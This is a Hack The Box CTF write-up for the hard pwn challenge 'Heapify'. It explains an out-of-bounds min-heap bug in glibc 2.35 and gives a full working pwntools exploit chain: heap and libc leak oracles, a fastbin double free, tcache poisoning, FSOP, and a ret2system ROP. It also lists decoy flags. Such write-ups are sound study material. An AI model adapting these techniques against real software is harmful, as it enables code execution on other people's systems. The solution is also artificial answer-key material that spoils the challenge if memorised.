---
type: challenge
platform: Hack The Box
category: "pwn"
difficulty: "hard"
status: Documents
date_started: 2026-07-21
date_completed: 2026-07-21
tags:
  - htb
  - challenge
---

# Heapify

## Overview

**Category:** pwn
**Difficulty:** hard
**Platform:** Hack The Box
**Date:** 2026-07-21

> [!note] Challenge Scenario
>
> > Heapify is the perfect answer to boring heap challenges, now twice as heapy with a heap on the heap. What could possibly go wrong?
>
> The wordplay "heap on the heap" / "twice as heapy" refers to a binary **min-heap (priority queue)** data structure allocated on the **glibc heap** — two allocator layers. This is a hard, fully address-independent multi-stage glibc 2.35 heap exploitation chain. Flag format `HTB{...}`.
>
> Provided files (`pwn_heapify/`): `heapify` (amd64 PIE ELF, NOT stripped, interp `./ld-2.35.so`), `ld-2.35.so`, `libc.so.6` (Ubuntu GLIBC 2.35-0ubuntu3.1).

## Enumeration

> [!warning] Not recorded
> No enumeration / reconnaissance steps were recorded in this writeup.

## Vulnerability

Full RELRO, stack canary, NX, PIE. glibc 2.35 (no `__malloc_hook`/`__free_hook`, safe-linking enabled). No `system` import in the binary.

`downheap` loops only while `current < count`, but **unconditionally loads BOTH children** `q[2i+1]` and `q[2i+2]` (reads them before checking bounds), then may swap the current node with the smaller child.

Because the queue allocation is a glibc `0x210` chunk and the first command chunk is immediately adjacent, out-of-bounds child indices alias the first command's fields. With `A = H + 0x210` = the first command's user pointer:

```
q[63] = A[-0x10]  (prev_size, normally 0)
q[64] = A[-8]     (size)
q[65] = A[0]      (priority)
q[66] = A[8]      (first 8 command bytes)
```

A 34-node heap forces the sift-down path `0 -> 1 -> 3 -> 7 -> 15 -> 32`, which reaches OOB children `65/66` while the post-remove count is 33. Setting the first command's `priority = A` and its command qword `= 0` makes child 65 the valid pointer `A` and child 66 NULL; a large replacement root swaps with child 65. This leaves `A` in the queue **after** `remove_min_cmd` frees the saved root `A` → reproducible **use-after-free / duplicate queue pointer**.

Note: `downheap` dereferences the imported child qword during the comparison (`*q[65]`), so the imported value must name readable mapped memory. This is why a raw address-independent bootstrap is impossible until the heap page is known — motivating the oracle in Stage 1.

## Exploitation

All stages were proven locally under the supplied `ld`/`libc` (Docker `linux/amd64`, `ubuntu:22.04`) and remotely. Fully address-independent: no ASLR bruteforce.

### Stage 1 — Address-independent heap leak via a priority-comparison oracle

A failed `%zu` conversion is induced with a single line `xflag\n`: `%zu` fails without changing qword 0, `getchar()` consumes `x`, and `fgets()` reads `flag\n`. Reallocating a sole tcache entry this way preserves `PROTECT_PTR(A, NULL) = A>>12` as its node **priority** while giving it the identifiable command `flag`.

```python
def stale(io, n):  # failed scanf preserves the qword, command becomes "flag"
    io.sendlineafter(b"> ", b"1")
    io.sendlineafter(b"command: ", str(n).encode())
    io.sendafter(b"priority: ", b"xflag\n")
    io.recvuntil(b"Enter command: ")
```

Then insert an `id` command with a guessed priority `G` and extract the minimum. The comparison branch is the oracle:

- `id` executes (output `uid=1337`) ⇒ `G < U` (the unknown), unknown remains queued;
- `flag` executes (output `Congratulations`) ⇒ `U <= G`; the guess remains, the unknown chunk is freed and regenerated with another failed scanf.

Retained upper-bound guesses never interfere because they are all `>= U`. An exact 35-bit binary search recovers the heap-page key in one process:

```python
hlo, hhi = 0, 1<<35
while hlo < hhi:
    mid = (hlo+hhi)//2; add(io, 0x38, mid); out = ex(io)
    if b"uid=1337" in out: hlo = mid+1
    elif b"Congratulations" in out:
        hhi = mid; stale(io, 0x70); hqueued += 1
key = hlo; A = (key<<12) + 0x4b0   # stable +0x4b0 offset within the page
```

Local `key=0x55555555b → A=0x55555555b4b0`; remote recovered e.g. `0x55c0fa106`, `0x55e9c3a40` on independently randomized sessions.

### Stage 2 — OOB alias bootstrap (UAF / duplicate queue pointer)

With exact `A` known, build the 34-node path and trigger the q65 import:

```python
p = [A+100]*34; p[0] = A; p[1],p[2] = A+10,A+20; p[3],p[4] = A+20,A+30
p[7],p[8] = A+30,A+40; p[15],p[16] = A+40,A+50; p[31],p[32] = A+60,A+50; p[33] = A+1000
for v in p[1:]: add(io, 0x28, v, b"")
ex(io); add(io, 0x70, 100, b"")   # A now aliased in queue after free(A)
```

### Stage 3 — Fastbin A,B,A duplicate under safe-linking

`size=0x18` → `malloc(0x20)` → glibc `0x30` chunk (later `0x70`→`0x80` for the arena/FSOP stages). Fill the matching tcache with 7 fillers, then free in exact `A,B,A` order. glibc 2.35 accepts the **non-consecutive** double free; safe-linking does not prevent A,B,A. Seven allocations drain the tcache; the next allocation takes A from the fastbin cycle and survives fastbin-to-tcache stashing, leaving duplicate A/B entries linked.

### Stage 4 — Safe-linked tcache poisoning → arbitrary aligned malloc

After stashing, `tcache[0x80]` is an alternating chain and the fastbin malloc returns A while another A remains linked. Writing priority `target ^ (A>>12)` poisons the stale A `fd` (safe-linking encode). The chosen target is the tcache_perthread_struct entries array so one poison converts into a **raw arbitrary tcache-head placement**:

```python
H = A-0x210; entry6 = H-0x1e0; entries0 = H-0x210
add(io, 0x70, direct_target ^ (A>>12), b"")   # returned A poisons stale A
```

`entry6 = H - 0x1e0 = A - 0x3f0` is the 0x80-class entry; poisoning it returns `entry6`, whose command bytes write a raw head into `entries[6]`, so the next `size=0x70` allocation returns that head directly. Yields repeatable arbitrary aligned malloc/write.

### Stage 5 — Libc leak via scanf-triggered malloc_consolidate

Nine `size=0x70` (⇒ `0x80`) commands; execute eight (7 tcache fillers + 1 guarded fastbin chunk), keep the ninth as a consolidation guard. Submit a 5000-digit `%zu` value so `vfscanf`'s large scratch allocation calls `malloc_consolidate`, moving the guarded fastbin chunk through unsorted into its smallbin:

```python
def consolidate(io):
    io.sendlineafter(b"> ", b"1")
    io.sendlineafter(b"command: ", b"9"*5000)
    io.recvuntil(b"Bad size!")
```

Drain tcache and reacquire the consolidated sorted `0x80` victim, then binary-search its untouched sentinel priority = smallbin-7 sentinel = `main_arena+0x70`:

```python
off = 0x219d50; base = leak - off   # supplied-libc offset (0x219d10 was WRONG by 0x40)
```

Local leak `0x7fffff7b2d50` → base `0x7fffff599000`; remote `0x7f8a7fc19d50` → base `0x7f8a7fa00000`. To keep the destructive comparison oracle repeatable, re-run consolidation and drain/reacquire the victim whenever an upper guess frees it to fastbin.

### Stage 6 — Stack leak via FSOP on `_IO_2_1_stdout_`

Supplied libc offsets: `_IO_2_1_stdout_ = libc+0x21a780`, `environ = libc+0x221200`. Arbitrary-allocate onto stdout and forge a partial FILE (offsets 0x08..0x40), leaving lock/wide_data/vtable untouched:

```python
fp  = p64(0)*3            # read_ptr / read_end / read_base
fp += p64(ENV)            # _IO_write_base = environ
fp += p64(ENV+8)          # _IO_write_ptr = environ+8
fp += p64(0)*3            # write_end=0 (force overflow) / buf_base / buf_end
add(io, 0x70, 0xfbad1887, fp)   # _flags triggers immediate flush
```

The flush emits 8 bytes of `*environ` — a stack pointer. Stable relation: `environ - saved_send_cmd_rip = 0x130`, so `saved_rip = environ_value - 0x130`.

### Stage 7 — Stack ROP (ret2system)

Prepositioned second/third tcache bin heads pivot an arbitrary allocation to `saved_rip-8`. Because command bytes arrive via `fgets(command, size)`, the ROP is delivered in one `<=0x37`-byte write. 16-byte alignment (double `ret`) matters for remote reliability. `system()` output returns over the socket (fd 1) even though the stdout FILE object is corrupted.

```python
head = p64(ret)+p64(ret) + p64(pop_rdi) + p64(cmdaddr) + p64(base+LIBC.symbols["system"])
chain = head + shcmd + b"\x00"     # inline command right after the chain
assert len(chain) <= 0x37
# retry the session if any ROP address byte contains 0x0a (fgets terminator)
bad = [hex(q) for q in addrs if b"\x0a" in p64(q)]
```

The effective inline command budget is `0x37 - 40 ≈ 15` bytes, so short commands and globs are required.

### Binary model

- Global `heap` (BSS, PIE+0x4050) points to `calloc(1, 0x200)`. Layout: `u32 count` at offset 0, then a min-heap array of `char*` pointers `q[i]` at `H+8+8*i`, valid indices `0..62` (max count 63).
- Functions: `upheap`, `downheap`, `add_cmd`, `remove_min_cmd`, `send_cmd`, `do_cmd`, `exec_cmd`, `menu`, `setup`, `main`.
- **send_cmd** (menu option 1 "Send a command"): reads `size` (`%zu`, checked `1..0x70`), `priority` (`%zu` into first qword), then `malloc(size+8)`; command text via `fgets(command, size, stdin)` into `+8`, NUL-terminated via `strcspn`; enqueued through `add_cmd -> upheap`. Each command chunk is `[uint64 priority][command bytes]`.
- **exec_cmd** (menu option 2 "Execute a command"): `remove_min_cmd(heap)` returns the min-priority command, then `do_cmd(cmd+8)`, then `free(cmd)`.
- **do_cmd** is a `strcmp` dispatcher for hardcoded strings: `flag`/`realflag`/`realflagpls` (decoys), plus `ratio`, `exit`, `help`, `id`, etc. It XOR/multiply-decodes on-stack byte arrays and `puts`/`printf` the results.

### The decoy trap (IMPORTANT — not the solution)

`do_cmd` contains three embedded flag strings, each printed by a hidden command:

- `flag` → `HTB{fo0L_m3_0nc3_sh4m3_0n_y0U}`
- `realflag` → `HTB{fo0L_m3_tw1c3_sh4m3_0n_mE}`
- `realflagpls` → `HTB{3_t1Me5_w45nT_tH3_Ch4rm!!}`

All three are **traps** and are rejected by the platform. The real flag lives in `/challenge/flag.txt` on the remote and requires the full exploit. The command names themselves ("fool me once/twice/three times") are the hint. Do not present any embedded string as the answer.

### Practical lessons / pitfalls

- **Decoy trap:** the three embedded `HTB{...}` strings (`fool me once/twice/three times`) are rejected by the platform; only `/challenge/flag.txt` counts.
- **Address-independent:** the priority-comparison oracle removes all ASLR bruteforce; a wrong OOB address instead crashes the single-shot process, so guessing is not viable — the oracle is the whole point.
- **Wrong libc offset:** the smallbin sentinel is at `main_arena+0x70 = libc+0x219d50`, not `0x219d10` (off by 0x40) — validate the exact bin pointer dynamically.
- **0x0a bytes:** every ROP address (`ret`, `pop rdi`, `system`, `cmdaddr`) must avoid `0x0a` (fgets line terminator); retry sessions until clean.
- **Stack alignment:** double `ret` for 16-byte alignment before `system()` was required for remote reliability.
- **Single remote instance:** connections must be **sequential**; parallel workers hung the service.
- **Slow remote oracle:** per-bit reconnect/consolidate makes the double binary search cost ~480s per full remote attempt (fast locally).
- **Command budget:** the inline `system` argument is ~15 bytes; use short commands and globs.

The full chain runs in a single process/connection via `libc_oracle.py`.

**Requirements:** Python 3 + pwntools; Docker with `linux/amd64` support for local runs only (the binary runs inside an `ubuntu:22.04` amd64 container, so an arm64/macOS host works via emulation). Run from the directory that contains `pwn_heapify/`.

```bash
# local (Docker linux/amd64, supplied ld/libc):
python3 libc_oracle.py INTEGRATE=1 ARBITRARY=1 FINAL=1
# => FINAL_OUT=...HTB{LOCAL_STACK_ROP_OK}
# (FINAL=1 bind-mounts the local `local_flag` file to /flag inside the container as the Docker proof.)


# remote (single instance, sequential connections only):
python3 libc_oracle.py INTEGRATE=1 ARBITRARY=1 FINAL=1 REMOTE=1 HOST=<ip> PORT=<port> CMD='cat /challenge/*'
```

Integrated ordering (from `libc_oracle.py`): libc oracle first (Stage 5) → drain queue → heap oracle (Stage 1) → clean one-node queue containing A → 34-node OOB path (Stage 2) → fastbin A,B,A (Stage 3) → tcache poison to `entries4`, prepositioning bin5→entries0 and bin6→stdout (Stage 4) → force bin6 count=1 → FSOP stdout partial overwrite → read environ (Stage 6) → pivot bin3 head to `saved_rip-8` → deliver ROP (Stage 7).

Flag enumeration over the RCE: `ls -a /`, `ls /challenge`, then `cat /challenge/*` (flag was in `/challenge/flag.txt`, not `/flag*`).

### Complete libc_oracle.py

The ROP auto-detects any `0x0a` bytes inside its addresses (`ret`, `pop rdi`, `system`, `cmdaddr`) and, if found, exits with code 7 (`reconnecting`) — just re-run on fresh ASLR until clean. The `local_flag` file holds a placeholder `HTB{LOCAL_STACK_ROP_OK}` so the Docker `FINAL=1` proof has something to `cat` from `/flag`.

```python
#!/usr/bin/env python3
from pwn import *
from pathlib import Path
BASE=Path(__file__).resolve().parent
context.log_level="info"
if args.DEBUG: context.log_level="debug"
capture_allocs=False
LIBC=ELF(str(BASE/"pwn_heapify/libc.so.6"),checksec=False)
def start():
 if args.REMOTE: return remote(args.HOST,int(args.PORT))
 c=["docker","run","--rm","-i","--platform","linux/amd64","-v",f"{BASE}:/work","-w","/work/pwn_heapify"]
 if args.FINAL: c += ["-v",f"{BASE}/local_flag:/flag:ro"]
 if args.TRACE: c += ["-e","LD_PRELOAD=/work/trace_alloc.so"]
 return process(c+["ubuntu:22.04","./heapify"])
def add(io,n,p,c=b"id"):
 io.sendlineafter(b"> ",b"1"); io.sendlineafter(b"command: ",str(n).encode()); seen=io.sendlineafter(b"priority: ",str(p).encode());
 if args.TRACE and (capture_allocs or b"0x7f" in seen): print(f"MALLOC_CAPTURE p={p:#x} {seen!r}")
 io.sendlineafter(b"command: ",c)
def stale(io,n):
 io.sendlineafter(b"> ",b"1"); io.sendlineafter(b"command: ",str(n).encode()); io.sendafter(b"priority: ",b"xflag\n"); io.recvuntil(b"Enter command: ")
def ex(io):
 io.sendlineafter(b"> ",b"2"); out=io.recvuntil(b"\n1. Send a command",drop=True)
 if args.TRACE and capture_allocs: print(f"FREE_CAPTURE {out!r}")
 return out
def consolidate(io):
 io.sendlineafter(b"> ",b"1"); io.sendlineafter(b"command: ",b"9"*5000); io.recvuntil(b"Bad size!")
def drains_and_stale(io):
 for i in range(1,8): add(io,0x70,i)
 stale(io,0x70)
 for _ in range(7): ex(io)


io=start(); MAX=(1<<64)-1
queued=0; recreates=0
# Eight frees: seven tcache entries plus a guarded 0x80 fastbin chunk.
for i in range(1,9): add(io,0x70,i)
add(io,0x70,MAX,b"help")
queued=9
for _ in range(8): ex(io)
queued=1
consolidate(io)
drains_and_stale(io) # victim now carries main_arena fd; tcache is full
queued=2

lo,hi=0x700000000000,0x800000000000
while lo<hi:
 mid=(lo+hi)//2; add(io,0x38,mid); out=ex(io)
 if b"uid=1337" in out: lo=mid+1
 elif b"Congratulations" in out:
  hi=mid
  # Unknown was freed to fastbin because its tcache bin is full.
  consolidate(io); drains_and_stale(io)
  queued += 1; recreates += 1
 else: raise RuntimeError(out)
 log.info(f"libc pointer range {lo:#x}..{hi:#x}")
leak=lo
# The consolidated 0x80 victim is sorted before our reallocation; its fd is
# the smallbin-7 sentinel at main_arena+0x70, offset 0x219d50 in this libc.
off=0x219d50; base=leak-off
print(f"arena_fd={leak:#x}"); print(f"libc_base={base:#x} aligned={base&0xfff==0}")


if args.INTEGRATE:
 # Empty the logical queue. The seven 0x80 tcache chunks remain known; the
 # original adjacent command C0 is the first or seventh allocation depending
 # on the regeneration parity.
 for _ in range(queued): ex(io)
 a_ord = 0 if recreates % 2 == 0 else 6
 for i in range(9): add(io,0x70,0 if i==a_ord else MAX,b"flag" if i==a_ord else b"id")
 ex(io)                    # C0=A0 is sole 0x80 tcache entry
 stale(io,0x70)            # priority A0>>12
 # Existing eight chunks are MAX and never beat the safe-null unknown.
 hlo,hhi=0,1<<35; hqueued=9
 while hlo<hhi:
  mid=(hlo+hhi)//2; add(io,0x38,mid); out=ex(io)
  if b"uid=1337" in out: hlo=mid+1
  elif b"Congratulations" in out:
   hhi=mid; stale(io,0x70); hqueued+=1
  else: raise RuntimeError(out)
 key=hlo; A=(key<<12)+0x4b0
 print(f"heap_key={key:#x} A={A:#x}")
 for _ in range(hqueued): ex(io)
 # A was freed before the MAX-priority siblings and is seventh in tcache.
 for i in range(7): add(io,0x70,A if i==6 else i+1,b"")
 for _ in range(6): ex(io)
 if args.FINAL:
  for sz in (0x38,0x48,0x58):
   for i in range(1,8): add(io,sz,i,b"")
   for _ in range(7): ex(io)
 # Clean one-node heap containing A; build the exact 34-node OOB path.
 p=[A+100]*34; p[0]=A; p[1],p[2]=A+10,A+20; p[3],p[4]=A+20,A+30
 p[7],p[8]=A+30,A+40; p[15],p[16]=A+40,A+50; p[31],p[32]=A+60,A+50; p[33]=A+1000
 for v in p[1:]: add(io,0x28,v,b"")
 ex(io); add(io,0x70,100,b"")
 print(f"integrated_alias=success libc={base:#x} A={A:#x}")
 if args.ARBITRARY:
  capture_allocs=True
  add(io,0x70,200,b"")
  for i in range(1,8): add(io,0x70,i,b"")
  if args.FINAL: log.info("FINAL ABA allocations done")
  for _ in range(11): ex(io)
  if args.FINAL: log.info("FINAL ABA frees done")
  for i in range(7): add(io,0x70,300+i,b"")
  H=A-0x210; entry6=H-0x1e0; entries0=H-0x210; entries4=entries0+0x20
  direct_target = entries4 if args.FINAL else (base+0x21a780 if args.STDOUT else (base+0x221200 if args.ENVTEST else entry6))
  add(io,0x70,direct_target^(A>>12),b"") # returned A poisons stale A
  add(io,0x70,401,b""); add(io,0x70,402,b"")
  if args.FINAL: log.info("FINAL poison pops done")
  if args.FINAL:
   ENV=base+0x221200; STDOUT=base+0x21a780; TC=H-0x290
   # entries4 allocation prepositions bin5->entries0 and bin6->stdout.
   add(io,0x70,TC,p64(entries0)+p64(STDOUT))
   # Bin4 returns the counts array. Preserve bin3/bin5 and force bin6 count=1.
   add(io,0x48,7<<48,p64((7<<16)|(1<<32)))
   fp=p64(0)*3+p64(ENV)+p64(ENV+8)+p64(0)*3
   add(io,0x70,0xfbad1887,fp)
   leakbuf=io.recvrepeat(2)
   candidates=[u64(leakbuf[i:i+8]) for i in range(max(0,len(leakbuf)-7))
               if 0x700000000000 <= u64(leakbuf[i:i+8]) < 0x800000000000]
   if not candidates: raise RuntimeError(f"no stack pointer in {leakbuf!r}")
   stack=candidates[0]; saved=stack-0x130; target=saved-8
   log.success(f"stack={stack:#x} saved_rip={saved:#x}")
   # stdout is corrupted, but stdin remains usable. Bin5 returns entries0;
   # command offset +0x10 installs target as the raw bin3 head.
   pivot=p64(0)*2+p64(target)
   io.send(b"1\n"+str(0x58).encode()+b"\n0\n"+pivot+b"\n")
   rop=ROP(LIBC); ret=base+rop.find_gadget(["ret"]).address
   pop_rdi=base+rop.find_gadget(["pop rdi","ret"]).address
   align=args.NOALIGN is None
   cmdaddr=saved+(40 if align else 32)
   shcmd=(args.CMD or b"cat /flag*")
   if isinstance(shcmd,str): shcmd=shcmd.encode()
   head=(p64(ret)+p64(ret) if align else p64(ret))+p64(pop_rdi)+p64(cmdaddr)+p64(base+LIBC.symbols["system"])
   chain=head+shcmd+b"\x00"
   addrs=(ret,pop_rdi,cmdaddr,base+LIBC.symbols["system"])
   bad=[hex(q) for q in addrs if b"\x0a" in p64(q)]
   if bad:
    log.warning(f"bad 0x0a in ROP addrs {bad}; reconnecting")
    io.close(); raise SystemExit(7)
   assert len(chain)<=0x37, f"chain too long {len(chain)}"
   io.send(b"1\n"+str(0x38).encode()+b"\n0\n"+chain+b"\n")
   out=b""
   import time as _t; t0=_t.time()
   while _t.time()-t0 < 20:
    try: out+=io.recv(timeout=2)
    except EOFError: break
    except Exception: pass
   print(f"FINAL_OUT={out!r}")
   import re as _re
   m=_re.search(rb"HTB\{[^}\n]+\}",out)
   if m: log.success("FLAG "+m.group().decode())
   io.close(); raise SystemExit
  if args.ENVTEST:
   ENV=base+0x221200
   stale(io,0x70)                  # malloc(environ), preserve its qword
   print(f"environ_allocation=success environ={ENV:#x}")
  elif args.STDOUT:
   ENV=base+0x221200; STDOUT=base+0x21a780
   # FILE offsets 0x08..0x40. Keep lock/wide_data/vtable untouched.
   fp  = p64(0)                    # _IO_read_ptr
   fp += p64(0)                    # _IO_read_end
   fp += p64(0)                    # _IO_read_base
   fp += p64(ENV)                  # _IO_write_base
   fp += p64(ENV+8)                # _IO_write_ptr
   fp += p64(0)                    # _IO_write_end: force overflow
   fp += p64(0)                    # _IO_buf_base
   fp += p64(0)                    # _IO_buf_end
   add(io,0x70,0xfbad1887,fp)
   data=io.recvrepeat(2)
   print(f"stdout_target={STDOUT:#x} environ={ENV:#x} raw={data!r}")
  else:
   add(io,0x70,H,b"")              # target entry[6], raw head=H
   add(io,0x70,50,p64(A))           # arbitrary allocation at H
   print(f"integrated_arbitrary=success target={H:#x} entry6={entry6:#x}")
io.close()
```

### Remote confirmation

The chain is fully address-independent and completes in one connection. It was re-verified against a fresh live instance: the recovered `libc_oracle.py` ran with **zero code changes** both locally and remotely. Representative recovered values from one live solve:

- `arena_fd=0x7ff82df15d50`
- `libc_base=0x7ff82dcfc000`
- `heap_key=0x55fc91b9a`
- `A=0x55fc91b9a4b0`
- `stack=0x7ffdecb2d798`
- `saved_rip=0x7ffdecb2d668`

> [!info] Tools Used
>
> - `python3`
> - `docker`
> - `pwntools`
> - `ghidra`
> - `gdb`

## Flag

`HTB{...}`
